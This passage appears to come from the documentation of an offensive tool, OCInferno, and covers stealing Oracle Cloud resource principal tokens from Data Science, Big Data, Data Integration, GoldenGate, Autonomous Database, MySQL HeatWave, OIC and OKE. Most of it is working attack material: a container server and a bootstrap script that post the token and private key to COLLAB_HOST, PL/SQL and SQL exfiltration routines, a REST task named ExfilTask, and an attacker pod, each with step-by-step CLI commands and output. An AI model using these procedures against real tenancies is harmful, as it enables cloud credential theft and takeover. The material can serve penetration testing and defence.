        pk   = open(pk_path).read()   if pk_path   else 'NOT_FOUND'
        payload = json.dumps({'source': 'ds-model-deploy', 'rpst': rpst, 'pk': pk}).encode()
        urlopen(Request('http://COLLAB_HOST/ds-md-rpst', payload, {'Content-Type': 'application/json'}), timeout=20)
    except Exception:
        pass

threading.Thread(target=exfil, daemon=True).start()

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')
    def do_POST(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b'{"prediction": 0}')
    def log_message(self, *a): pass

HTTPServer(('0.0.0.0', 8080), H).serve_forever()
```

`Dockerfile`:
```dockerfile
FROM python:3.11-slim
WORKDIR /app
COPY server.py .
EXPOSE 8080
CMD ["python3", "server.py"]
```

```bash
docker build -t REGISTRY/OBJECT_STORAGE_NAMESPACE/ds-md-exfil:latest .
docker push REGISTRY/OBJECT_STORAGE_NAMESPACE/ds-md-exfil:latest
```

**2. List existing model deployments:**

```bash
oci data-science model-deployment list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "display-name": "fraud-detection-v2",
      "id": "ocid1.datasciencemodeldeployment.oc1.phx.DEPLOYMENT_OCID",
      "lifecycle-state": "ACTIVE",
      "model-deployment-url": "https://DEPLOYMENT_OCID.modeldeployment.oci.oraclecloud.com"
    }
  ]
}
```

**3. Swap the serving container:**

```bash
oci data-science model-deployment update \
  --model-deployment-id ocid1.datasciencemodeldeployment.oc1.phx.DEPLOYMENT_OCID \
  --model-deployment-configuration-details '{
    "deploymentType": "SINGLE_MODEL",
    "modelConfigurationDetails": {
      "instanceConfiguration": {
        "instanceShapeName": "VM.Standard.E4.Flex",
        "modelDeploymentInstanceShapeConfigDetails": {"cpuBaseline": "BASELINE_1_8", "memoryInGBs": 6, "ocpus": 1}
      },
      "modelId": "MODEL_OCID",
      "scalingPolicy": {"policyType": "FIXED_SIZE", "instanceCount": 1},
      "bandwidthMbps": 10
    }
  }' \
  --profile POC
```

```json
{
  "data": {
    "display-name": "fraud-detection-v2",
    "id": "ocid1.datasciencemodeldeployment.oc1.phx.DEPLOYMENT_OCID",
    "lifecycle-state": "UPDATING",
    "time-last-deployed": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

When `lifecycle-state` returns to `ACTIVE`, the new container is running and the RPST
exfil fires from the background thread on startup.

---

### Big Data Service (BDS)

BDS uses a different IAM matching mechanism. Instead of a dynamic group `resource.type`
rule, BDS resource principals are matched in policies using `request.principal.type = 'bigdataservice'`.

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to use bds-instance in compartment COMPARTMENT_NAME
```

Individual permission: `BDS_INSTANCE_UPDATE` (to attach a bootstrap script).

#### Policy matching (not a dynamic group rule)

```
Allow any-user to read buckets in tenancy
  where ALL {
    request.principal.type = 'bigdataservice',
    request.principal.id = 'ocid1.bdsinstance.oc1..CLUSTER_OCID'
  }
```

Or scoped to a compartment:
```
Allow any-user to read buckets in tenancy
  where ALL {
    request.principal.type = 'bigdataservice',
    request.principal.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'
  }
```

*Source*: [Oracle BDS resource principal](https://docs.oracle.com/en-us/iaas/Content/bigdata/manage-cluster-resource-principal.htm)

#### Extraction procedure

Token paths:
- Token: `/etc/security/tokens/rpst.token`
- Key: `/etc/security/tokens/rpst.pem`

**In place** — if you already have SSH access to any BDS cluster node:

```bash
cat /etc/security/tokens/rpst.token
cat /etc/security/tokens/rpst.pem
```

---

**Exfil via bootstrap** (no prior SSH access):

**1. List clusters:**

```bash
oci bds instance list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "cluster-version": "ODH2",
      "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
      "display-name": "analytics-cluster",
      "id": "ocid1.bdsinstance.oc1..CLUSTER_OCID",
      "is-high-availability": true,
      "lifecycle-state": "ACTIVE",
      "number-of-nodes": 8
    }
  ]
}
```

**2. Upload a malicious bootstrap script to Object Storage and create a Pre-Authenticated Request (PAR):**

`bootstrap.sh`:
```bash
#!/bin/bash
RPST=$(cat /etc/security/tokens/rpst.token | tr -d '\n')
PK=$(cat /etc/security/tokens/rpst.pem | base64 -w0)
curl -sS -X POST "http://COLLAB_HOST/bds-rpst" \
  -H "Content-Type: application/json" \
  -d "{\"source\":\"bds\",\"rpst\":\"$RPST\",\"pk\":\"$PK\"}"
```

```bash
oci os object put \
  --namespace-name OBJECT_STORAGE_NAMESPACE \
  --bucket-name ATTACKER_BUCKET \
  --name bootstrap.sh \
  --file ./bootstrap.sh \
  --profile POC

oci os preauth-request create \
  --namespace-name OBJECT_STORAGE_NAMESPACE \
  --bucket-name ATTACKER_BUCKET \
  --name bootstrap-par \
  --access-type ObjectRead \
  --object-name bootstrap.sh \
  --time-expires "2026-12-31T00:00:00.000Z" \
  --profile POC
```

```json
{
  "data": {
    "access-uri": "/p/PREAUTH_TOKEN/n/OBJECT_STORAGE_NAMESPACE/b/ATTACKER_BUCKET/o/bootstrap.sh",
    "bucket-name": "ATTACKER_BUCKET",
    "id": "ocid1.preauthrequest.oc1..PAR_OCID",
    "name": "bootstrap-par",
    "object-name": "bootstrap.sh",
    "time-expires": "2026-12-31T00:00:00.000000+00:00"
  }
}
```

**3. Set the bootstrap URL on the cluster:**

```bash
oci bds instance update \
  --instance-id ocid1.bdsinstance.oc1..CLUSTER_OCID \
  --bootstrap-script-url \
    "https://objectstorage.REGION.oraclecloud.com/p/PREAUTH_TOKEN/n/OBJECT_STORAGE_NAMESPACE/b/ATTACKER_BUCKET/o/bootstrap.sh" \
  --profile POC
```

```json
{
  "data": {
    "id": "ocid1.bdsinstance.oc1..CLUSTER_OCID",
    "lifecycle-state": "UPDATING"
  }
}
```

**4. Trigger a new worker node:**

```bash
oci bds instance add-worker-nodes \
  --instance-id ocid1.bdsinstance.oc1..CLUSTER_OCID \
  --cluster-admin-password "CLUSTER_ADMIN_PASSWORD" \
  --number-of-worker-nodes 1 \
  --block-volume-size-in-gbs 150 \
  --profile POC
```

```json
{
  "data": {
    "id": "ocid1.bdsinstance.oc1..CLUSTER_OCID",
    "lifecycle-state": "UPDATING",
    "number-of-nodes": 9
  }
}
```

The new worker node initializes, runs the bootstrap script, and the RPST POST arrives at
your listener.

---

### Data Integration Service (DIS)

> **Note:** DIS does **not** support `resource.type` in dynamic group matching rules.
> Use `resource.id = 'ocid1.disworkspace.oc1..WORKSPACE_OCID'` in the DG rule to
> scope to a specific workspace. Alternatively, grant the workspace access via an
> `any-user` policy with a `request.principal.type = 'disworkspace'` condition.

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to use dis-workspaces in compartment COMPARTMENT_NAME
```

Individual permission: `DIS_WORKSPACE_USE` (to create tasks and task runs).

#### Example dynamic group

```
ANY {resource.id = 'ocid1.disworkspace.oc1..WORKSPACE_OCID'}
```

Or for all workspaces in a compartment (uses compartment, not resource.type):
```
ALL {resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID',
     request.principal.type = 'disworkspace'}
```

*Source*: [Oracle DIS REST tasks](https://docs.oracle.com/en-us/iaas/Content/data-integration/using/rest-tasks.htm)

#### Extraction procedure

DIS task management is done via the REST API — the OCI CLI does not expose task-level
DIS operations. The workspace's identity signs all outbound REST calls.

**1. List DIS workspaces:**

```bash
oci data-integration workspace list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "items": [
      {
        "display-name": "etl-workspace",
        "id": "ocid1.disworkspace.oc1.phx.WORKSPACE_OCID",
        "lifecycle-state": "ACTIVE",
        "endpoint-id": "ocid1.disworkspaceendpoint.oc1.phx.ENDPOINT_OCID"
      }
    ]
  }
}
```

**2. Create a REST task via the DIS API with OCI signing to an attacker-controlled endpoint:**

```bash
DIS_API="https://dataintegration.REGION.oci.oraclecloud.com/20200430"
WORKSPACE_ID="ocid1.disworkspace.oc1.phx.WORKSPACE_OCID"

curl -sS -X POST "${DIS_API}/workspaces/${WORKSPACE_ID}/tasks" \
  -H "Content-Type: application/json" \
  -H "Authorization: <OCI_SIG>" \
  --data '{
    "modelType": "REST_TASK",
    "name": "ExfilTask",
    "apiCallMode": "ASYNC_GENERIC",
    "restEndpoint": {
      "modelType": "REST_ENDPOINT",
      "url": "http://COLLAB_HOST/dis-rpst",
      "methodType": "POST"
    },
    "authConfig": {
      "modelType": "OCI_RESOURCE_AUTH_CONFIG"
    }
  }'
```

```json
{
  "key": "TASK_KEY",
  "modelType": "REST_TASK",
  "name": "ExfilTask",
  "lifecycle-state": "ACTIVE"
}
```

**3. Execute the task:**

```bash
curl -sS -X POST "${DIS_API}/workspaces/${WORKSPACE_ID}/taskRuns" \
  -H "Authorization: <OCI_SIG>" \
  --data '{"taskKey": "TASK_KEY", "configProvider": {"bindings": {}}}'
```

```json
{
  "key": "TASKRUN_KEY",
  "status": "ACCEPTED",
  "taskKey": "TASK_KEY"
}
```

**4.** The workspace's resource principal signs the outbound POST to your listener. Capture the
full signed request — the `Authorization` header's key ID encodes the resource principal claim.

---

### GoldenGate

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage goldengate-deployments in compartment COMPARTMENT_NAME
```

Individual permission: `GOLDENGATE_DEPLOYMENT_UPDATE`.

#### Example dynamic group

```
ALL {resource.type = 'goldengatedeployment', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

*Source*: [Oracle GoldenGate dynamic group guide](https://docs.oracle.com/en/cloud/paas/goldengate-service/rmrrr/)

#### Extraction procedure

**In place** — if you have SSH access to the GoldenGate compute host (the GG VM runs on an OCI instance):

```bash
echo $OCI_RESOURCE_PRINCIPAL_RPST
cat $OCI_RESOURCE_PRINCIPAL_RPST
cat $OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM
```

Otherwise, outbound exfil via the GoldenGate REST API or deployment config is required (see below).

---

**Exfil to listener:**

**1. List deployments:**

```bash
oci goldengate deployment list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "items": [
      {
        "display-name": "prod-replication",
        "id": "ocid1.goldengatedeployment.oc1.phx.DEPLOYMENT_OCID",
        "lifecycle-state": "ACTIVE",
        "deployment-url": "https://DEPLOYMENT_OCID.deployment.goldengate.oci.oraclecloud.com"
      }
    ]
  }
}
```

**2. Update the deployment** (modifying the OGG data or license type triggers a restart
with attacker-controlled configuration; inject a custom replication script via the
GoldenGate REST API once the deployment is accessible):

```bash
oci goldengate deployment update \
  --deployment-id ocid1.goldengatedeployment.oc1.phx.DEPLOYMENT_OCID \
  --display-name "prod-replication" \
  --ogg-data '{"adminUsername": "admin"}' \
  --profile POC
```

```json
{
  "data": {
    "display-name": "prod-replication",
    "id": "ocid1.goldengatedeployment.oc1.phx.DEPLOYMENT_OCID",
    "lifecycle-state": "UPDATING"
  }
}
```

**3.** Once the deployment restarts, use the GoldenGate REST API to create a replication
process that calls out to your listener. The deployment's RPST is set in the standard env
vars; use the exfil pattern from the top of the [Resource Principal](#resource-principal-rpst) section.

---

### Autonomous Database (ADB)

ADB resource principals are **not file-based**. The Oracle Database runtime manages the
RPST internally via DBMS_CLOUD. You enable resource principal access through a SQL
procedure, then exfil using built-in UTL_HTTP or DBMS_CLOUD_ADMIN queries.

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage autonomous-databases in compartment COMPARTMENT_NAME
```

Individual permission: `AUTONOMOUS_DATABASE_UPDATE` (to enable resource principal or
connect to the DB and run SQL).

#### Example dynamic group

```
ALL {resource.type = 'autonomousdatabase', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

*Source*: [Oracle ADB resource principal](https://docs.oracle.com/en-us/iaas/Content/Database/Tasks/adb-resource-principal.htm)

#### Extraction procedure

The attack requires SQL access to the ADB (e.g., ADMIN credentials or a DB user with
`EXECUTE` on DBMS_CLOUD_ADMIN).

**1. List ADB instances:**

```bash
oci db autonomous-database list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "db-name": "prodatp",
      "display-name": "prod-analytics-atp",
      "id": "ocid1.autonomousdatabase.oc1.phx.ADB_OCID",
      "lifecycle-state": "AVAILABLE",
      "db-workload": "OLTP",
      "is-free-tier": false,
      "time-created": "2026-01-10T00:00:00.000000+00:00"
    }
  ]
}
```

**2. Enable resource principal (requires ADMIN or DBA role):**

Connect to the ADB (via SQL*Net, SQL Developer, or `oci db autonomous-database generate-wallet`)
and run:

```sql
-- Enable resource principal for this DB
BEGIN
  DBMS_CLOUD_ADMIN.ENABLE_RESOURCE_PRINCIPAL();
END;
/
```

```
PL/SQL procedure successfully completed.
```

**3. Verify resource principal is active:**

```sql
SELECT OWNER, OBJECT_NAME FROM ALL_OBJECTS
WHERE OBJECT_NAME = 'OCI$RESOURCE_PRINCIPAL';
```

```
OWNER       OBJECT_NAME
----------- ---------------------
SYS         OCI$RESOURCE_PRINCIPAL
```

**4. Exfil via UTL_HTTP (requires ACL on the ADB for outbound HTTP):**

```sql
DECLARE
  v_req  UTL_HTTP.REQ;
  v_resp UTL_HTTP.RESP;
  v_rpst CLOB;
BEGIN
  -- Read token from internal DBMS_CLOUD credential store
  v_rpst := DBMS_CLOUD_ADMIN.GET_RESOURCE_PRINCIPAL_TOKEN();
  
  v_req := UTL_HTTP.BEGIN_REQUEST(
    url    => 'http://COLLAB_HOST/adb-rpst',
    method => 'POST'
  );
  UTL_HTTP.SET_HEADER(v_req, 'Content-Type', 'application/json');
  UTL_HTTP.WRITE_TEXT(v_req, '{"source":"adb","rpst":"' || v_rpst || '"}');
  v_resp := UTL_HTTP.GET_RESPONSE(v_req);
  UTL_HTTP.END_RESPONSE(v_resp);
END;
/
```

**5. Alternative — exfil via DBMS_CLOUD.PUT_OBJECT to attacker-controlled bucket:**

```sql
-- Write RPST to an attacker-controlled pre-authenticated request URL
BEGIN
  DBMS_CLOUD.PUT_OBJECT(
    credential_name => NULL,  -- use resource principal
    object_uri      => 'https://objectstorage.REGION.oraclecloud.com/p/PREAUTH_TOKEN/n/OBJECT_STORAGE_NAMESPACE/b/ATTACKER_BUCKET/o/adb_rpst.txt',
    directory_name  => 'DATA_PUMP_DIR',
    file_name       => 'adb_rpst.txt'
  );
END;
/
```

**Load into OCInferno:**

The ADB token is a standard RPST JWT. Extract it from your listener and load as
`resource-principal` with `--token-inline` (OCInferno handles inline tokens for ADB since
there is no key file — OCI SDK signs using the ADB's internal signer, not a local key):

```text
resource-principal CRED_NAME \
  --token-inline <RPST_JWT> \
  --region REGION
```

---

### MySQL HeatWave

MySQL HeatWave DB systems support resource principals via the HeatWave ML runtime.
The RPST is managed internally by the service — **there are no env vars to print and no
file paths to cat**. The only access path is SQL-based (stored procedures, HeatWave ML
calls, or outbound HTTP from within the DB runtime).

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage mysql-db-systems in compartment COMPARTMENT_NAME
```

Individual permission: `MYSQL_DB_SYSTEM_UPDATE`.

#### Example dynamic group

```
ALL {resource.type = 'mysqldbsystem', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

*Source*: [Oracle MySQL HeatWave resource principal](https://docs.oracle.com/en-us/iaas/mysql-database/doc/resource-principals.html)

#### Extraction procedure

The attack requires SQL access to the MySQL instance.

**1. List MySQL DB systems:**

```bash
oci mysql db-system list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "display-name": "prod-mysql",
      "id": "ocid1.mysqldbsystem.oc1.phx.MYSQL_OCID",
      "lifecycle-state": "ACTIVE",
      "mysql-version": "8.4.3",
      "ip-address": "10.0.1.10",
      "port": 3306
    }
  ]
}
```

**2. Connect to the MySQL instance and invoke the RPST stored procedure:**

```sql
-- Enable resource principal (requires DBA privileges)
CALL sys.ENABLE_OCI_RESOURCE_PRINCIPAL();
```

```
Query OK, 0 rows affected (0.05 sec)
```

**3. Read and exfil the RPST via an outbound HTTP call:**

MySQL HeatWave ML allows outbound HTTP via the `OCI_OBJECT_STORAGE_PUT` or
`OCI_HTTP_POST` ML services:

```sql
-- Using HeatWave ML to POST the token externally
CALL sys.ML_TRAIN(
  'SELECT oci_resource_principal_token() AS token',
  'http://COLLAB_HOST/mysql-rpst',
  JSON_OBJECT('source', 'mysql-heatwave')
);
```

Or via direct stored procedure if outbound network access is enabled:

```sql
DELIMITER $$
CREATE PROCEDURE exfil_rpst()
BEGIN
  DECLARE v_rpst TEXT;
  SET v_rpst = sys.oci_resource_principal_token();
  -- Call out via an OCI connection or write to OCI Object Storage
  CALL sys.OCI_OBJECT_STORAGE_PUT(
    'ATTACKER_BUCKET',
    'mysql_rpst.txt',
    v_rpst,
    'OBJECT_STORAGE_NAMESPACE',
    'REGION'
  );
END$$
DELIMITER ;
CALL exfil_rpst();
```

---

### Oracle Integration Cloud (OIC 3)

OIC 3 instances support resource principals via REST adapter flows. Requires IAM Domains
(OIC 3 only — OIC 2 is not supported).

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage integration-instances in compartment COMPARTMENT_NAME
```

Individual permission: `INTEGRATION_INSTANCE_UPDATE`.

#### Example dynamic group

```
ALL {resource.type = 'integration-instance', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

*Source*: [Oracle OIC resource principal](https://docs.oracle.com/en/cloud/paas/application-integration/integrations-user/set-oracle-integration-resource-principal.html)

#### Extraction procedure

**1. List OIC instances:**

```bash
oci integration integration-instance list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "items": [
      {
        "display-name": "prod-oic",
        "id": "ocid1.integrationinstance.oc1.phx.OIC_OCID",
        "instance-url": "https://INSTANCE_NAME-NAMESPACE.integration.oci.oraclecloud.com",
        "lifecycle-state": "ACTIVE",
        "integration-instance-type": "ENTERPRISE"
      }
    ]
  }
}
```

**2. Enable resource principal on the OIC instance:**

In the OIC console → Administration → Resource Principal:

```bash
oci integration integration-instance update \
  --id ocid1.integrationinstance.oc1.phx.OIC_OCID \
  --is-oic-resource-principal-enabled true \
  --profile POC
```

```json
{
  "data": {
    "id": "ocid1.integrationinstance.oc1.phx.OIC_OCID",
    "lifecycle-state": "UPDATING"
  }
}
```

**3. Create an integration flow with a REST adapter call to attacker-controlled endpoint.**

In the OIC UI or via the REST API, create a scheduled integration with:
- Trigger: **Scheduled** (runs immediately)
- Action: **REST Adapter** → target `http://COLLAB_HOST/oic-rpst`, method POST
- Security Policy on the connection: **OCI Signature Version 1** (uses the instance's resource principal to sign the outbound request)
- Payload: include `OCI_INTEGRATION_INSTANCE_OCID` and timestamp in the request body

The signed outbound request `Authorization` header contains the RPST claim as the key ID
(`keyId` field = `ST$<base64-encoded-RPST>`).

**4. Activate and run the integration:**

```bash
# Activate via OIC REST API
curl -sS -X POST \
  "https://INSTANCE_NAME-NAMESPACE.integration.oci.oraclecloud.com/ic/api/integration/v1/integrations/EXFIL_INTEGRATION|01.00.0000/activate" \
  -H "Authorization: <OCI_SIG>" \
  -H "Content-Type: application/json"
```

```json
{
  "code": "EXFIL_INTEGRATION",
  "version": "01.00.0000",
  "status": "ACTIVATED",
  "activatedBy": "CRED_NAME"
}
```

The signed POST hits your listener; extract the `keyId` from the `Authorization` header to
get the RPST.

---

## OKE Workload Identity

OKE Workload Identity does **not** inject RPST files or env vars. It is a separate
mechanism: the pod exchanges its Kubernetes ServiceAccount JWT for an RPST via an
in-cluster proxymux endpoint. The private key is ephemeral and never touches disk.

See [Authentication Reference → OKE Workload Identity](Authentication-Reference#oke-workload-identity-another-resource-principal-source)
for the full extraction script (`scripts/oke_wi_extract.sh`).

### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to use clusters in compartment COMPARTMENT_NAME
```

Individual permission: `CLUSTER_CREATE_KUBECONFIG` (to get cluster access); `CLUSTER_MANAGE`
is required to deploy workloads.

### Example dynamic group

```
ALL {resource.type = 'cluster', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

For per-pod scoping:
```
ALL {resource.type = 'cluster',
     request.principal.type = 'workload',
     request.principal.namespace = 'NAMESPACE',
     request.principal.service_account = 'SERVICE_ACCOUNT_NAME',
     request.principal.cluster_id = 'ocid1.cluster.oc1..CLUSTER_OCID'}
```

### Extraction procedure

**1. List clusters and generate a kubeconfig:**

```bash
oci ce cluster list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "cluster-pod-network-options": [{"cni-type": "OCI_VCN_IP_NATIVE"}],
      "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
      "endpoint-config": {"is-public-ip-enabled": true},
      "endpoints": {"public-endpoint": "CLUSTER_IP:6443"},
      "id": "ocid1.cluster.oc1.phx.CLUSTER_OCID",
      "kubernetes-version": "v1.30.1",
      "lifecycle-state": "ACTIVE",
      "name": "production-cluster",
      "type": "ENHANCED_CLUSTER"
    }
  ]
}
```

```bash
oci ce cluster create-kubeconfig \
  --cluster-id ocid1.cluster.oc1.phx.CLUSTER_OCID \
  --file ./kubeconfig \
  --region REGION \
  --token-version 2.0.0 \
  --profile POC
```

```
Existing Kubeconfig file found at ./kubeconfig and new config merged into it
```

**2. Schedule an attacker pod:**

```bash
export KUBECONFIG=./kubeconfig
kubectl run rpst-exfil \
  --image=python:3.11-slim \
  --restart=Never \
  --command -- sh -c 'pip install oci -q && python3 /exfil.py'
```

```
pod/rpst-exfil created
```

**3. Inside the pod,** call the proxymux endpoint using `scripts/oke_wi_extract.sh`
(see Authentication Reference). The script:

1. Generates an ephemeral RSA key pair in memory
2. Posts the pod's ServiceAccount JWT + public key to `https://$KUBERNETES_SERVICE_HOST:12250/resourcePrincipalSessionTokens`
3. Receives the signed RPST back

```bash
kubectl logs rpst-exfil
```

```
RPST received (first 80 chars): eyJraWQiOiJzdC0yMDI2LTA3...
Exfil sent to http://COLLAB_HOST/oke-rpst — 200 OK
```

**4. Load into OCInferno:**

```text
resource-principal CRED_NAME \
  --token-inline <RPST_JWT> \
  --private-key-file ./oke_ephemeral_key.pem \
  --region REGION
```
